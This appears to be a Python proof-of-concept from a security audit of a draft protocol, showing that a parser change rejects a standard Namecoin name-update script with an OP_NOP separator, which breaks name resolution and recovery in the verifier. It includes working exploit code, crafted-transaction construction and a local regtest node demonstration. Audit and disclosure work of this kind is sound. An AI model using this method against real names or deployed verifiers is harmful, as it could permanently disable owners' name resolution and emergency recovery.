#!/usr/bin/env python3
"""PoC B-03 [BLOCKER]: Second-Order Regression in D22-FIX-06 (`parse_name_output_raw` `had_drop_op`
+ SPEC-02 §3.2:127) — Rejects Standard Mainnet-Relayable (`-acceptnonstdtxn=0`) `OP_NOP`-Only
`CNameScript` Outputs, Permanently Bricking ColdNamecoinObserver -> Tier1Verifier
(`history_truncated=True`), `0x0c` Emergency Recovery, & Tier-2 SPV!

Target: SealLink v1.0.0-draft.22 @ commit 20750efe02d677e7ec7922bb781577bebe9f4c81
Root Cause:
  tools/seallink_ref.py:2720-2726 (`parse_name_output_raw`) + spec/SPEC-02-ledger-and-names.md:127

While fixing empty-tail `CNameScript` (`D22-FIX-06` / `R21-3 H-02`), `parse_name_output_raw` added
`had_drop_op` requiring at least one `OP_DROP` (`0x75`) or `OP_2DROP` (`0x6d`), rejecting `OP_NOP`-only
separators (`0x61`) that `draft.21` ACCEPTED and that Namecoin Core v28.0 `CNameScript` accepts as
100% consensus-valid AND **standard mainnet-relayable** under `-acceptnonstdtxn=0`!

Specifically, `OP_NAME_UPDATE <name> <val> OP_NOP <P2WPKH>`:
  - Decodes in Namecoin Core `nc28.0` `decodescript` as `nameOp: name_update` + `type: witness_v0_keyhash`;
  - Passes `testmempoolaccept` under `-acceptnonstdtxn=0` (`allowed: True` — ZERO mining power required!);
  - Mines cleanly, enters `name_history`, and spends cleanly back to canonical `NAME_UPDATE` under `-acceptnonstdtxn=0`;
  - YET `sl.parse_name_output_raw()` returns `None`!

Impact:
  One standard mainnet tx by a compromised `B_1` owner key (or prior seller/registrar) permanently sets
  `history_truncated = True` in `ColdNamecoinObserver`, permanently bricking:
    - `Tier1Verifier.resolve_name` (`NAME_HISTORY_UNAVAILABLE`);
    - `Tier1Verifier.verify_origin_and_status` (`ORIGIN_STATUS_INCOMPLETE` — killing `0x0c` recovery forever!);
    - Tier-2 SPV (`verify_tier2_name_history_page` -> `TICKET_PROOF_INVALID`).

Includes:
  - Unit & E2E ColdNamecoinObserver -> Tier1Verifier POSITIVE EXPLOIT ASSERTIONS;
  - NEGATIVE CONTROLS (canonical `OP_DROP <P2WPKH>` succeeds; `P2A` `51024e73` non-name output still rejected as `None`);
  - LIVE Namecoin Core `nc28.0` regtest `-acceptnonstdtxn=0` proof (automatically executed when `namecoind`
    is found on `PATH` or `~/.local/bin/namecoind`, proving standard mainnet relay acceptance & spend-back!).
"""
from __future__ import annotations

import hashlib
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from nc_rpc_adapter import ColdNamecoinObserver
from seallink_verifier import ChainView, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def build_op_nop_name_update(name: bytes, val: bytes, tail_spk: bytes) -> bytes:
    """Consensus-valid & standard (-acceptnonstdtxn=0) Namecoin CNameScript: OP_NAME_UPDATE <name> <val> OP_NOP <tail>."""
    return bytes([0x53]) + sl._push_data(name) + sl._push_data(val) + bytes([0x61]) + tail_spk


def run_observer_e2e(*, use_op_nop: bool) -> tuple[bool, bool, str | None]:
    """Run ColdNamecoinObserver.observe_name -> Tier1Verifier.resolve_name with OP_NOP vs OP_DROP separator."""
    tip_h = 750000
    now = 1770000000
    btimes = {h: now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    k_o = kp("alice-owner")
    k_g = kp("alice-grant")
    val_good = json.dumps({"link": {"grant": k_g["xonly"]}}, separators=(",", ":"), sort_keys=True).encode()

    tx_fund = h32("fund")
    tx_new = h32("alice-new")
    tx_fu = h32("alice-fu")
    tx_u1 = h32(f"alice-u1-{'nop' if use_op_nop else 'drop'}")
    tx_u2 = h32(f"alice-u2-{'nop' if use_op_nop else 'drop'}")

    new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(k_o["spk"]), hash20=b"\xaa" * 20).hex()
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_o["spk"]), name=b"id/alice", rand=b"\x01" * 20, value=val_good).hex()
    if use_op_nop:
        u1_spk = build_op_nop_name_update(b"id/alice", b"{}", bytes.fromhex(k_o["spk"])).hex()
    else:
        u1_spk = (bytes([0x53]) + sl._push_data(b"id/alice") + sl._push_data(b"{}") + bytes([0x75]) + bytes.fromhex(k_o["spk"])).hex()
    u2_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_o["spk"]), name=b"id/alice", value=val_good).hex()

    def mk_tx(txid: str, h: int, vin: list[dict[str, Any]], vout: list[dict[str, Any]], ver: int = 0x7100) -> dict[str, Any]:
        return {
            "txid": txid,
            "hash": txid,
            "version": ver,
            "size": 250,
            "vsize": 180,
            "locktime": 0,
            "vin": vin,
            "vout": vout,
            "blockhash": bh(h),
            "confirmations": tip_h - h + 1,
            "blocktime": btimes[h],
            "time": btimes[h],
        }

    def vin(pt: str, pv: int) -> dict[str, Any]:
        return {"txid": pt, "vout": pv, "scriptSig": {"hex": ""}, "txinwitness": [DUMMY_DER, k_o["cpk"]], "sequence": 0xFFFFFFFF}

    def vout(n: int, spk: str) -> dict[str, Any]:
        return {"value": 0.0001, "n": n, "scriptPubKey": {"hex": spk}}

    txs = {
        tx_fund: mk_tx(tx_fund, 748000, [{"coinbase": "01020304", "sequence": 0xFFFFFFFF}], [vout(0, k_o["spk"])], ver=2),
        tx_new: mk_tx(tx_new, 748050, [vin(tx_fund, 0)], [vout(0, new_spk)]),
        tx_fu: mk_tx(tx_fu, 748100, [vin(tx_new, 0)], [vout(0, fu_spk)]),
        tx_u1: mk_tx(tx_u1, 748150, [vin(tx_fu, 0)], [vout(0, u1_spk)]),
        tx_u2: mk_tx(tx_u2, 748200, [vin(tx_u1, 0)], [vout(0, u2_spk)]),
    }
    hist = [
        {"name": "id/alice", "value": val_good.decode(), "txid": tx_fu, "vout": 0, "height": 748100, "expires_in": 35000, "expired": False},
        {"name": "id/alice", "value": "{}", "txid": tx_u1, "vout": 0, "height": 748150, "expires_in": 35000, "expired": False},
        {"name": "id/alice", "value": val_good.decode(), "txid": tx_u2, "vout": 0, "height": 748200, "expires_in": 35000, "expired": False},
    ]

    def rpc(method: str, *params: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": tip_h, "headers": tip_h, "bestblockhash": bh(tip_h), "mediantime": now - 300, "time": now, "initialblockdownload": False, "verificationprogress": 1.0}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": tip_h}}
        if method == "getblockcount":
            return tip_h
        if method == "getblockhash":
            h_q = int(params[0])
            return GENESIS if h_q == 0 else bh(h_q)
        if method == "getblockheader":
            h_str = params[0]
            h = next(k for k in btimes if bh(k) == h_str)
            return {"hash": h_str, "height": h, "time": btimes[h], "mediantime": btimes[h] - 300, "confirmations": tip_h - h + 1, "previousblockhash": bh(h - 1)}
        if method == "getblock":
            h_str = params[0]
            h = next(k for k in btimes if bh(k) == h_str)
            btxs = [td for td in txs.values() if td["blockhash"] == h_str]
            return {"hash": h_str, "height": h, "time": btimes[h], "mediantime": btimes[h] - 300, "confirmations": tip_h - h + 1, "tx": btxs if (len(params) > 1 and params[1] == 2) else [t["txid"] for t in btxs]}
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            return txs[params[0]]
        if method == "gettxout":
            return {"bestblock": bh(tip_h), "confirmations": 1800, "value": 0.0001, "scriptPubKey": {"hex": u2_spk}} if (params[0] == tx_u2 and int(params[1]) == 0) else None
        if method == "name_history":
            return list(hist) if params[0] == "id/alice" else []
        if method == "name_show":
            return hist[-1]
        raise RuntimeError(f"Unsupported RPC: {method} {params}")

    obs = ColdNamecoinObserver(
        rpc,
        [("peer-a", rpc)],
        network="main",
        clock_mode="operational",
        clock_now_fn=lambda: now,
        credible_utc_interval_fn=lambda: (now - 5, now + 5),
    )
    cv_raw = obs.build_chain_view(extra_names=["id/alice"])
    cv = ChainView(cv_raw)
    nrec = cv.raw["names"]["id/alice"]
    v = Tier1Verifier("main", GENESIS, enforce_schemas=True, require_jsonschema=True)
    _, err = v.resolve_name("id/alice", cv, require_writer=False)
    return bool(cv.raw.get("node_reachable")), bool(nrec.get("history_truncated")), err


def find_nc_bins() -> tuple[str, str] | None:
    d_bin = shutil.which("namecoind") or str(Path.home() / ".local/bin/namecoind")
    c_bin = shutil.which("namecoin-cli") or str(Path.home() / ".local/bin/namecoin-cli")
    if Path(d_bin).is_file() and Path(c_bin).is_file():
        return d_bin, c_bin
    return None


def free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def run_live_nc28_standard_policy_proof(d_bin: str, c_bin: str) -> None:
    """Prove LIVE on Namecoin Core nc28.0 with `-acceptnonstdtxn=0` (mainnet standardness policy)
    that `OP_NAME_UPDATE <name> <val> OP_NOP <P2WPKH>` is accepted by testmempoolaccept, mined into
    a real block, recorded in name_history, and spent cleanly back to canonical NAME_UPDATE!"""
    rpc_port = free_port()
    p2p_port = free_port()
    with tempfile.TemporaryDirectory(prefix="seallink-b03-nc28-") as td:
        proc = subprocess.Popen(
            [
                d_bin,
                "-regtest",
                f"-datadir={td}",
                f"-rpcport={rpc_port}",
                f"-port={p2p_port}",
                "-server=1",
                "-listen=0",
                "-namehistory=1",
                "-txindex=1",
                "-acceptnonstdtxn=0",
                "-rpcuser=u",
                "-rpcpassword=p",
                "-fallbackfee=0.0001",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        cli_base = [c_bin, "-regtest", f"-datadir={td}", f"-rpcport={rpc_port}", "-rpcuser=u", "-rpcpassword=p"]

        def cli(*args: str) -> str:
            r = subprocess.run(cli_base + list(args), capture_output=True, text=True, check=True)
            return r.stdout.strip()

        try:
            for _ in range(50):
                try:
                    cli("getblockcount")
                    break
                except subprocess.CalledProcessError:
                    time.sleep(0.1)
            cli("createwallet", "w")
            addr = cli("getnewaddress", "", "bech32")
            cli("generatetoaddress", "110", addr)
            nr = json.loads(cli("name_new", "id/noptest"))
            cli("generatetoaddress", "12", addr)
            fu_txid = cli("name_firstupdate", "id/noptest", nr[1], nr[0], "{}")
            cli("generatetoaddress", "2", addr)

            fu_tx = json.loads(cli("getrawtransaction", fu_txid, "true"))
            name_vout = next(o["n"] for o in fu_tx["vout"] if "nameOp" in o["scriptPubKey"])
            addr_spk = json.loads(cli("getaddressinfo", addr))["scriptPubKey"]

            # Build OP_NAME_UPDATE "id/noptest" "{}" OP_NOP <P2WPKH>
            nop_script_hex = build_op_nop_name_update(b"id/noptest", b"{}", bytes.fromhex(addr_spk)).hex()
            dec = json.loads(cli("decodescript", nop_script_hex))
            assert dec.get("nameOp", {}).get("op") == "name_update" and dec.get("type") == "witness_v0_keyhash", dec

            # Fund + build version=0x7100 tx spending the name output + fee coin
            addr_chg = cli("getnewaddress", "", "bech32")
            unspent = [u for u in json.loads(cli("listunspent")) if u["amount"] > 1.0][0]
            raw = cli(
                "createrawtransaction",
                json.dumps([{"txid": fu_txid, "vout": name_vout}, {"txid": unspent["txid"], "vout": unspent["vout"]}]),
                json.dumps([{addr: 0.01}, {addr_chg: round(unspent["amount"] - 0.0102, 8)}]),
            )
            # Patch tx version -> 0x7100 (little-endian 00710000) and output 0 scriptPubKey -> nop_script_hex
            raw_b = bytearray(bytes.fromhex(raw))
            raw_b[0:4] = (0x7100).to_bytes(4, "little")
            # Replace first occurrence of addr_spk length+bytes with nop_script length+bytes
            old_spk_b = bytes.fromhex(addr_spk)
            new_spk_b = bytes.fromhex(nop_script_hex)
            old_chunk = bytes([len(old_spk_b)]) + old_spk_b
            new_chunk = bytes([len(new_spk_b)]) + new_spk_b
            idx = raw_b.find(old_chunk)
            assert idx > 0
            patched = bytes(raw_b[:idx]) + new_chunk + bytes(raw_b[idx + len(old_chunk) :])
            signed = json.loads(cli("signrawtransactionwithwallet", patched.hex()))
            assert signed["complete"] is True

            # Test under MAINNET STANDARDNESS POLICY (-acceptnonstdtxn=0)!
            tma = json.loads(cli("testmempoolaccept", json.dumps([signed["hex"]])))
            assert tma[0]["allowed"] is True, f"nc28.0 rejected OP_NOP tx: {tma}"
            nop_txid = cli("sendrawtransaction", signed["hex"])
            cli("generatetoaddress", "1", addr)

            # Spend cleanly back to canonical NAME_UPDATE under -acceptnonstdtxn=0
            spend_back_txid = cli("name_update", "id/noptest", '{"recovered":true}')
            cli("generatetoaddress", "1", addr)
            nh = json.loads(cli("name_history", "id/noptest"))
            assert any(e["txid"] == nop_txid for e in nh) and nh[-1]["txid"] == spend_back_txid
            assert sl.parse_name_output_raw(bytes.fromhex(nop_script_hex)) is None
            print(
                f"[LIVE nc28.0 -acceptnonstdtxn=0 PROOF] decodescript=witness_v0_keyhash | "
                f"testmempoolaccept.allowed=True | mined={nop_txid[:16]}... | "
                f"spend_back={spend_back_txid[:16]}... | parse_name_output_raw=None!"
            )
        finally:
            try:
                cli("stop")
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
                proc.wait(timeout=5)


def main() -> None:
    print("=== PoC B-03 [BLOCKER]: D22-FIX-06 Regression Rejects Standard Mainnet OP_NOP-Only CNameScript ===")

    k_o = kp("unit-owner")
    p2wpkh = bytes.fromhex(k_o["spk"])
    nop_script = build_op_nop_name_update(b"id/alice", b"{}", p2wpkh)
    drop_script = bytes([0x53]) + sl._push_data(b"id/alice") + sl._push_data(b"{}") + bytes([0x75]) + p2wpkh
    p2a_script = bytes.fromhex("51024e73")

    # 1. Unit assertions (positive exploit + negative controls)
    p_nop = sl.parse_name_output_raw(nop_script)
    p_drop = sl.parse_name_output_raw(drop_script)
    p_p2a = sl.parse_name_output_raw(p2a_script)
    print(f"[UNIT] OP_NOP <P2WPKH> -> {p_nop} | OP_DROP <P2WPKH> -> {p_drop['op'] if p_drop else None} | P2A -> {p_p2a}")
    assert p_nop is None, "Expected D22-FIX-06 regression: parse_name_output_raw returns None on OP_NOP-only separator"
    assert p_drop is not None and p_drop["op"] == "NAME_UPDATE" and p_drop["trailing_script_pubkey"] == k_o["spk"]
    assert p_p2a is None

    # 2. E2E ColdNamecoinObserver -> Tier1Verifier.resolve_name
    reach_neg, trunc_neg, err_neg = run_observer_e2e(use_op_nop=False)
    print(f"[NEGATIVE CONTROL: OP_DROP <P2WPKH>]  node_reachable={reach_neg} | history_truncated={trunc_neg} | resolve_name err={err_neg}")
    assert reach_neg is True and trunc_neg is False and err_neg is None

    reach_exp, trunc_exp, err_exp = run_observer_e2e(use_op_nop=True)
    print(f"[POSITIVE EXPLOIT: OP_NOP <P2WPKH>]   node_reachable={reach_exp} | history_truncated={trunc_exp} | resolve_name err={err_exp}")
    assert reach_exp is True and trunc_exp is True and err_exp == "NAME_HISTORY_UNAVAILABLE"

    # 3. Live Namecoin Core nc28.0 regtest proof (-acceptnonstdtxn=0) if installed
    bins = find_nc_bins()
    if bins is not None:
        run_live_nc28_standard_policy_proof(bins[0], bins[1])
    else:
        print("[LIVE nc28.0 PROOF] Skipped (namecoind binary not found on PATH or ~/.local/bin).")

    print("B-03 REPRODUCED SUCCESSFULLY (standard OP_NOP CNameScript bricks ColdNamecoinObserver -> Tier1Verifier).")


if __name__ == "__main__":
    main()
